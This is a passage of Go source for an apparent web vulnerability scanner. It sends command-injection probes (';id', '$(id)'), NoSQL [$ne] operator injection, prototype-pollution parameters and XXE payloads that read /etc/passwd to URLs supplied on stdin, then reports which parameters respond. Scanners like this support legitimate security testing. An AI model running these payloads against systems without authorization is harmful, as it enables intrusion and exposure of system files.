		exampleURL := montarURLRaw(baseURL, exampleParams, "%27")
		results = append(results, formatNotVuln("SQLi", "GET", exampleURL))
	}

	return results
}

func extractStatusCode(headers string) int {
	// Parse "HTTP/1.1 200 OK" or "HTTP/1.0 500 Internal Server Error"
	lines := strings.SplitN(headers, "\n", 2)
	if len(lines) == 0 {
		return 0
	}
	parts := strings.Fields(strings.TrimSpace(lines[0]))
	if len(parts) < 2 {
		return 0
	}
	var code int
	fmt.Sscanf(parts[1], "%d", &code)
	return code
}

func detectSQLErrors(body string) string {
	bodyLower := strings.ToLower(body)
	patterns := map[string]string{
		"you have an error in your sql syntax": "MySQL",
		"warning: mysql":                       "MySQL",
		"unclosed quotation mark":              "MSSQL",
		"microsoft ole db":                     "MSSQL",
		"sql server":                           "MSSQL",
		"pg_query":                             "PostgreSQL",
		"psqlexception":                        "PostgreSQL",
		"unterminated quoted string":            "PostgreSQL",
		"syntax error at or near":              "PostgreSQL",
		"ora-":                                 "Oracle",
		"oracle error":                         "Oracle",
		"sqlite3.operationalerror":             "SQLite",
		"unrecognized token":                   "SQLite",
		"sqlstate":                             "SQL",
		"jdbc":                                 "Java-SQL",
		"hibernate":                            "Hibernate",
	}
	for pattern, db := range patterns {
		if strings.Contains(bodyLower, pattern) {
			return fmt.Sprintf("SQL-error: %s (%s)", db, pattern)
		}
	}
	return ""
}

// testCmdInjection: cluster-first, then narrow down on hit.
func testCmdInjection(baseURL string, params []string) []string {
	var results []string

	payloads := []string{
		";id",
		"|id",
		"$(id)",
		"`id`",
		"&&id",
		"||id",
	}

	// Phase 1: cluster test — all params with each payload
	for _, rawPayload := range payloads {
		encodedPayload := url.QueryEscape(rawPayload)
		for _, cluster := range chunkSlice(params, clusterSize) {
			testURL := montarURLRaw(baseURL, cluster, encodedPayload)
			if testURL == "" {
				continue
			}

			_, body, _, err := fetchFullResponse("GET", testURL, "")
			if err != nil {
				continue
			}

			if !detectCmdOutput(body) {
				continue
			}

			// Anti-FP: check baseline
			cleanURL := montarURLRaw(baseURL, cluster, "efx123safe")
			_, cleanBody, _, err := fetchFullResponse("GET", cleanURL, "")
			if err == nil && detectCmdOutput(cleanBody) {
				continue
			}

			// Phase 2: narrow down which param
			for _, param := range cluster {
				pURL := montarURLRaw(baseURL, []string{param}, encodedPayload)
				if pURL == "" {
					continue
				}
				_, pBody, _, err := fetchFullResponse("GET", pURL, "")
				if err != nil {
					continue
				}
				if detectCmdOutput(pBody) {
					pCleanURL := montarURLRaw(baseURL, []string{param}, "efx123safe")
					_, pCleanBody, _, err := fetchFullResponse("GET", pCleanURL, "")
					if err == nil && detectCmdOutput(pCleanBody) {
						continue
					}
					results = append(results, formatVuln("Command-Injection", "GET", pURL,
						fmt.Sprintf("param=%s payload=%q — id output detected", param, rawPayload)))
					return results
				}
			}

			// Cluster hit but can't isolate param
			results = append(results, formatVuln("Command-Injection", "GET", testURL,
				fmt.Sprintf("cluster=%d params payload=%q — id output detected", len(cluster), rawPayload)))
			return results
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, url.QueryEscape(payloads[0]))
		results = append(results, formatNotVuln("Command-Injection", "GET", exampleURL))
	}

	return results
}

func detectCmdOutput(body string) bool {
	idPattern := regexp.MustCompile(`uid=\d+\([a-zA-Z0-9_-]+\)`)
	return idPattern.MatchString(body)
}

// testNoSQLi: cluster-first with [$ne] operator appended to param names.
// Phase 1: cluster baseline (normal), cluster with [$ne] suffix, compare sizes.
// Phase 2: narrow down on hit.
func testNoSQLi(baseURL string, params []string) []string {
	var results []string

	for _, cluster := range chunkSlice(params, clusterSize) {
		// Phase 1: cluster baseline
		normalURL := montarURLRaw(baseURL, cluster, "efx123")
		if normalURL == "" {
			continue
		}
		_, normalBody, _, err := fetchFullResponse("GET", normalURL, "")
		if err != nil {
			continue
		}
		normalSize := len(normalBody)
		normalHeaders, _, _, _ := fetchFullResponse("GET", normalURL, "")
		normalStatus := extractStatusCode(normalHeaders)

		// Build cluster with [$ne] suffix on each param
		neCluster := make([]string, len(cluster))
		for i, p := range cluster {
			neCluster[i] = p + "[$ne]"
		}
		neURL := montarURLRaw(baseURL, neCluster, "")
		if neURL == "" {
			continue
		}
		neHeaders, neBody, _, err := fetchFullResponse("GET", neURL, "")
		if err != nil {
			continue
		}
		neSize := len(neBody)
		neStatus := extractStatusCode(neHeaders)

		// Check: 500 crash on operator
		if neStatus == 500 && normalStatus != 500 {
			// Phase 2: narrow down
			for _, param := range cluster {
				pNeURL := montarURLRaw(baseURL, []string{param + "[$ne]"}, "")
				if pNeURL == "" {
					continue
				}
				pH, _, _, _ := fetchFullResponse("GET", pNeURL, "")
				if extractStatusCode(pH) == 500 {
					detail := fmt.Sprintf("param=%s[$ne] | normal=%d, operator=500", param, normalStatus)
					results = append(results, formatVuln("NoSQLi", "GET", pNeURL, detail))
					return results
				}
			}
			detail := fmt.Sprintf("cluster=%d params[$ne] | normal=%d, operator=500", len(cluster), normalStatus)
			results = append(results, formatVuln("NoSQLi", "GET", neURL, detail))
			return results
		}

		// Check: size differential
		sizeDiff := neSize - normalSize
		if sizeDiff > 500 {
			// Anti-FP: random bracket
			randCluster := make([]string, len(cluster))
			for i, p := range cluster {
				randCluster[i] = p + "[random]"
			}
			randURL := montarURLRaw(baseURL, randCluster, "test")
			if randURL != "" {
				_, randBody, _, err := fetchFullResponse("GET", randURL, "")
				if err == nil && (len(randBody)-normalSize) > 500 {
					continue
				}
			}

			// Phase 2: narrow down
			for _, param := range cluster {
				pNormalURL := montarURLRaw(baseURL, []string{param}, "efx123")
				pNeURL := montarURLRaw(baseURL, []string{param + "[$ne]"}, "")
				if pNormalURL == "" || pNeURL == "" {
					continue
				}
				_, pNormalBody, _, _ := fetchFullResponse("GET", pNormalURL, "")
				_, pNeBody, _, _ := fetchFullResponse("GET", pNeURL, "")
				pDiff := len(pNeBody) - len(pNormalBody)
				if pDiff > 500 {
					detail := fmt.Sprintf("param=%s | normal=%dB, $ne=%dB(+%d)", param, len(pNormalBody), len(pNeBody), pDiff)
					bodyLower := strings.ToLower(pNeBody)
					if strings.Contains(bodyLower, "mongoerror") || strings.Contains(bodyLower, "bson") {
						detail += " | MongoDB-error"
					}
					results = append(results, formatVuln("NoSQLi", "GET", pNeURL, detail))
					return results
				}
			}

			detail := fmt.Sprintf("cluster=%d params | normal=%dB, $ne=%dB(+%d)", len(cluster), normalSize, neSize, sizeDiff)
			results = append(results, formatVuln("NoSQLi", "GET", neURL, detail))
			return results
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleParams := params
		if len(exampleParams) > 10 {
			exampleParams = exampleParams[:10]
		}
		exampleURL := montarURLRaw(baseURL, exampleParams, "[$ne]=")
		results = append(results, formatNotVuln("NoSQLi", "GET", exampleURL))
	}

	return results
}

// testProtoPollution injects __proto__[polluted]=efx and constructor[prototype][polluted]=efx.
// Checks if "polluted" or "efx" appears in response where it wasn't before (baseline comparison).
func testProtoPollution(baseURL string, params []string) []string {
	var results []string

	marker := "efxpolluted" + fmt.Sprintf("%d", rand.Intn(9999))

	payloads := []struct {
		paramSuffix string
		label       string
	}{
		{"__proto__[polluted]", "__proto__"},
		{"constructor[prototype][polluted]", "constructor.prototype"},
		{"__proto__.polluted", "__proto__-dot"},
		{"constructor.prototype.polluted", "constructor-dot"},
	}

	// Get baseline
	_, baselineBody, _, err := fetchFullResponse("GET", baseURL, "")
	if err != nil {
		return results
	}
	baselineLower := strings.ToLower(baselineBody)

	for _, pp := range payloads {
		testURL := montarURLRaw(baseURL, []string{pp.paramSuffix}, url.QueryEscape(marker))
		if testURL == "" {
			continue
		}

		_, body, _, err := fetchFullResponse("GET", testURL, "")
		if err != nil {
			continue
		}

		bodyLower := strings.ToLower(body)

		// Check if marker appears in response but NOT in baseline
		if strings.Contains(bodyLower, marker) && !strings.Contains(baselineLower, marker) {
			// Anti-FP: check if it's just reflected as parameter (input reflection)
			// Real prototype pollution changes OTHER properties in the response
			// Count occurrences: if marker appears only in what looks like our param echo, skip
			markerCount := strings.Count(bodyLower, marker)
			paramEcho := strings.Count(bodyLower, "polluted")

			if markerCount > 1 || paramEcho > 2 {
				results = append(results, formatVuln("Prototype-Pollution", "GET", testURL,
					fmt.Sprintf("technique=%s marker=%s appeared %dx in response (baseline=0)", pp.label, marker, markerCount)))
				return results
			}
		}

		// Also check: does adding __proto__ cause 500 (crash = server-side proto pollution)
		headers, _, _, _ := fetchFullResponse("GET", testURL, "")
		status := extractStatusCode(headers)
		if status == 500 {
			normalURL := montarURLRaw(baseURL, []string{"normal"}, "test")
			normalHeaders, _, _, _ := fetchFullResponse("GET", normalURL, "")
			normalStatus := extractStatusCode(normalHeaders)
			if normalStatus != 500 {
				results = append(results, formatVuln("Prototype-Pollution", "GET", testURL,
					fmt.Sprintf("technique=%s caused 500 (normal=%d) — server-side crash", pp.label, normalStatus)))
				return results
			}
		}
	}

	if len(results) == 0 && !onlyPOC {
		exampleURL := montarURLRaw(baseURL, []string{"__proto__[polluted]"}, marker)
		results = append(results, formatNotVuln("Prototype-Pollution", "GET", exampleURL))
	}

	return results
}

// testXXE sends XML payloads via POST with Content-Type: application/xml.
// Checks for /etc/passwd content or error messages indicating XML parsing.
func testXXE(baseURL string, params []string) []string {
	var results []string

	xxePayloads := []struct {
		body  string
		label string
		match string
	}{
		{
			`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>`,
			"file-entity",
			"root:x:0:0",
		},
		{
			`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root><data>&xxe;</data></root>`,
			"hostname-entity",
			"",
		},
		{
			`<?xml version="1.0"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe "efxtech-xxe-confirmed">]><root>&xxe;</root>`,
			"internal-entity",
			"efxtech-xxe-confirmed",
		},
	}

	for _, xxe := range xxePayloads {
		// Try POST to base URL with XML content-type
		client := &http.Client{
			Timeout: time.Duration(timeoutSec) * time.Second,
			Transport: &http.Transport{
				TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
			},
			CheckRedirect: func(req *http.Request, via []*http.Request) error {
				return http.ErrUseLastResponse
			},
		}

		req, err := http.NewRequest("POST", baseURL, strings.NewReader(xxe.body))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/xml")
		req.Header.Set("User-Agent", userAgent)

		resp, err := client.Do(req)
		if err != nil {
			continue
		}

		bodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 50000))
		resp.Body.Close()
		body := string(bodyBytes)
		bodyLower := strings.ToLower(body)

		// Check for entity expansion
		if xxe.match != "" && strings.Contains(bodyLower, strings.ToLower(xxe.match)) {
			results = append(results, formatVuln("XXE", "POST", baseURL,
				fmt.Sprintf("technique=%s match=%q status=%d", xxe.label, xxe.match, resp.StatusCode)))
			return results
		}

		// Check for XML parsing errors (indicates XML parser is processing our input)
		xmlErrors := []string{
			"xmlparseerror", "xml parsing error", "saxparseexception",
			"entity", "doctype", "dtd", "<!entity",
			"org.xml.sax", "javax.xml", "lxml.etree",
			"simplexml", "domparser", "xmlreader",
		}
		for _, pattern := range xmlErrors {
			if strings.Contains(bodyLower, pattern) {
				// XML parser engaged but entity blocked — note as lead, not full vuln
				// Only report if it's a real parser error, not generic error page
				if resp.StatusCode >= 400 && resp.StatusCode != 404 && resp.StatusCode != 405 {
					results = append(results, formatVuln("XXE-Lead", "POST", baseURL,
						fmt.Sprintf("technique=%s xml_parser_engaged=%q status=%d (entity may be blocked, try OOB)",
							xxe.label, pattern, resp.StatusCode)))
					return results
				}
				break
			}
		}
	}

	// Also try each param as XML injection point (GET with XML-ish values)
	for _, param := range params {
		xmlPayload := url.QueryEscape(`<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`)
		testURL := montarURLRaw(baseURL, []string{param}, xmlPayload)
		if testURL == "" {
			continue
		}

		_, body, _, err := fetchFullResponse("GET", testURL, "")
		if err != nil {
			continue
		}

		if strings.Contains(strings.ToLower(body), "root:x:0:0") {
			results = append(results, formatVuln("XXE-XInclude", "GET", testURL,
				fmt.Sprintf("param=%s — XInclude resolved /etc/passwd", param)))
			return results
		}
	}

	if len(results) == 0 && !onlyPOC {
		results = append(results, formatNotVuln("XXE", "POST", baseURL))
	}

	return results
}

func parseVulnTypes() map[int]bool {
	selected := make(map[int]bool)
	if vulnTypes == "" {
		for i := 1; i <= 12; i++ {
			selected[i] = true
		}
		return selected
	}

	parts := strings.Split(vulnTypes, ",")
	for _, part := range parts {
		var num int
		fmt.Sscanf(strings.TrimSpace(part), "%d", &num)
		if num >= 1 && num <= 12 {
			selected[num] = true
		}
	}
	return selected
}

func processURL(rawURL string, selectedVulns map[int]bool) {
	if !strings.HasPrefix(rawURL, "http://") && !strings.HasPrefix(rawURL, "https://") {
		rawURL = "http://" + rawURL
	}

	u, err := url.Parse(rawURL)
	if err != nil || u.Host == "" {
		return
	}

	body, _ := fetchBody(rawURL)

	pSet := make(map[string]struct{})

	if body != "" {
		for _, k := range extractParamNamesFromBody(body, mode) {
			if k != "" {
				pSet[k] = struct{}{}
			}
		}
	}

	for _, k := range queryKeysFromURL(u) {
		if k != "" {
			pSet[k] = struct{}{}
		}
	}

	for _, k := range getFuzzParamsList() {
		pSet[k] = struct{}{}
	}

	if len(pSet) == 0 {
		return
	}

	params := make([]string, 0, len(pSet))
	for k := range pSet {
		params = append(params, k)
	}
	sort.Strings(params)

	selectedParams := getRandomParams(params, paramCount)

	if selectedVulns[VULN_XSS_REFLECTED] {
		for _, res := range testXSSReflected(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_XSS_SCRIPT] {
		for _, res := range testXSSScript(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_CRLF] {
		for _, res := range testCRLF(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_REDIRECT] {
		for _, res := range testRedirect(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_LINK_MANIP] {
		for _, res := range testLinkManip(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_SSTI] {
		for _, res := range testSSTI(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_PATH_TRAVERSAL] {
		for _, res := range testPathTraversal(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_SQLI] {
		for _, res := range testSQLi(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_CMDI] {
		for _, res := range testCmdInjection(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_NOSQLI] {
		for _, res := range testNoSQLi(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_PROTO_POLL] {
		for _, res := range testProtoPollution(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}

	if selectedVulns[VULN_XXE] {
		for _, res := range testXXE(rawURL, selectedParams) {
			fmt.Println(res)
		}
	}
}

func main() {
	flag.Parse()

	if concurrency < 1 {
		concurrency = 1
	}
	if concurrency > 500 {
		concurrency = 500
	}
	if maxIdleConns < concurrency {
		maxIdleConns = concurrency * 2
	}

	if requestsPerSec > 0 {
		rateLimiter = NewRateLimiter(requestsPerSec)
	}

	initClientPool()
	rand.Seed(time.Now().UnixNano())

	selectedVulns := parseVulnTypes()

	scanner := bufio.NewScanner(os.Stdin)
	var urls []string
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" {
			urls = append(urls, line)
		}
	}

	if len(urls) == 0 {
		fmt.Fprintf(os.Stderr, "Usage: echo 'http://target.com' | go run scanner.go -vulns 1,2,3,4,5,6,7\n")
		os.Exit(1)
	}

	jobs := make(chan string, len(urls))
	var wg sync.WaitGroup

	for i := 0; i < concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for url := range jobs {
				processURL(url, selectedVulns)
			}
		}()
	}

	for _, url := range urls {
		jobs <- url
	}
	close(jobs)

	wg.Wait()
}
